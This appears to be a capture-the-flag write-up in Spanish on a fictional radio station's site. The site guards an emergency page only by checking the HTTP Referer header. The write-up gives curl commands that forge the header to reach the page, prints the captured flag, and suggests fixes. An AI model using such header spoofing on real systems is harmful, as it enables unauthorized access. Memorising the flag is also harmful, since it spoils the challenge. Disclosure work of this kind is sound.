# Evasión de control de acceso por confianza en la cabecera HTTP `Referer` (`GET /emergencia`) — Emisora Barranquero

**Flag / Contraseña de aire:** `VDP{lote8_w22_ncrtqelrcvpn6y}`

## Resumen

El sitio web de Emisora Barranquero protege la página de la cabina de emergencia (`GET /emergencia`) verificando únicamente la cabecera HTTP **`Referer`** enviada por el cliente, esperando que coincida con el tablero de la intranet (`https://intranet.barranquero.test/tablero`), URL que además figura publicada en la guía pública `/voluntarios`.

Dado que la cabecera `Referer` es controlada íntegramente por quien realiza la petición HTTP y no constituye un mecanismo de autenticación ni autorización, cualquier cliente externo (mediante `curl` o un proxy HTTP) puede falsificar `Referer: https://intranet.barranquero.test/tablero` y acceder directamente a `/emergencia` (`HTTP 200`), obteniendo la parrilla de emergencia y la contraseña de aire `VDP{lote8_w22_ncrtqelrcvpn6y}`.

---

## Pasos para reproducir

### 1. Identificar la ruta protegida y la URL de origen esperada en `/voluntarios`

En `GET /voluntarios` (*Si se va la luz*), el sitio documenta públicamente:
- El enlace a `/emergencia` (*«Lo lleva a la cabina»*).
- La dirección del tablero interno: `https://intranet.barranquero.test/tablero`.
- La lógica de validación: *«No le va a pedir clave: la cabina ve que usted llega desde el tablero y sabe que es de la casa»*.

### 2. Contraste explícito: peticiones sin `Referer` o con `Referer` distinto (`403`)

1. **Sin cabecera `Referer`:**
   ```bash
   curl -i https://53d7f9821ac2.vpd.do/emergencia
   ```
   **Respuesta:** `HTTP/2 403`.
2. **Con `Referer` de otra página del mismo sitio (`/voluntarios`):**
   ```bash
   curl -i -H "Referer: https://53d7f9821ac2.vpd.do/voluntarios" https://53d7f9821ac2.vpd.do/emergencia
   ```
   **Respuesta:** `HTTP/2 403`.

### 3. Falsificar la cabecera `Referer` para acceder a `/emergencia`

Enviando la cabecera `Referer: https://intranet.barranquero.test/tablero`:

```bash
curl -i -H "Referer: https://intranet.barranquero.test/tablero" https://53d7f9821ac2.vpd.do/emergencia
```

**Respuesta observada (`HTTP/2 200`):**

```html
<section class="wrap" data-page="emergencia">
  <div class="cabina">
    <h1>Cabina de emergencia</h1>
    <p>Respire. La planta aguanta seis horas y la gente está esperando la hora.</p>
    <div class="aire">
      <h2>Contraseña de aire</h2>
      <p class="aire__marca" id="contrasena">VDP{lote8_w22_ncrtqelrcvpn6y}</p>
      <p>El cerro le entrega la señal a quien la diga. No la repita al aire ni la deje anotada.</p>
    </div>
    ...
```

Se obtiene la contraseña de aire exacta: `VDP{lote8_w22_ncrtqelrcvpn6y}`.

---

## Impacto

- **Toma de la señal de transmisión de emergencia:** cualquier atacante en Internet sin credenciales ni acceso a la red del estudio puede leer la contraseña de aire (`VDP{lote8_w22_ncrtqelrcvpn6y}`), pedir la señal en el cerro por radioteléfono y transmitir mensajes no autorizados a toda la cordillera.
- **Exposición de procedimientos internos de contingencia:** también queda expuesta la parrilla de emergencia y el protocolo de comunicación con el cerro.

---

## Remediación sugerida

### Corrección de la causa raíz (servidor)

1. **Reemplazar la comprobación de `Referer` por autenticación y autorización reales:**
   - Exigir inicio de sesión con credenciales individuales para los voluntarios/técnicos antes de servir `/emergencia` (por ejemplo, sesión autenticada en servidor + rol autorizado).
   - Nunca utilizar cabeceras HTTP controladas por el cliente (`Referer`, `Origin`, `X-Forwarded-For`) como mecanismo de control de acceso.
2. **Aislar la página de emergencia a la red interna real:**
   - Si `/emergencia` solo debe usarse desde el estudio, alojarla exclusivamente en la red privada/VPN junto a `intranet.barranquero.test` (sin exponerla en el servidor público).

### Controles adicionales de defensa en profundidad

3. **Rotar la contraseña de aire** (`VDP{lote8_w22_ncrtqelrcvpn6y}`) y evitar publicar la arquitectura ni URLs internas en páginas públicas (`/voluntarios`).

---

## Referencias

- **CWE-290:** *Authentication Bypass by Spoofing*
- **CWE-287:** *Improper Authentication*
- **OWASP Top 10 (A01:2021):** *Broken Access Control*
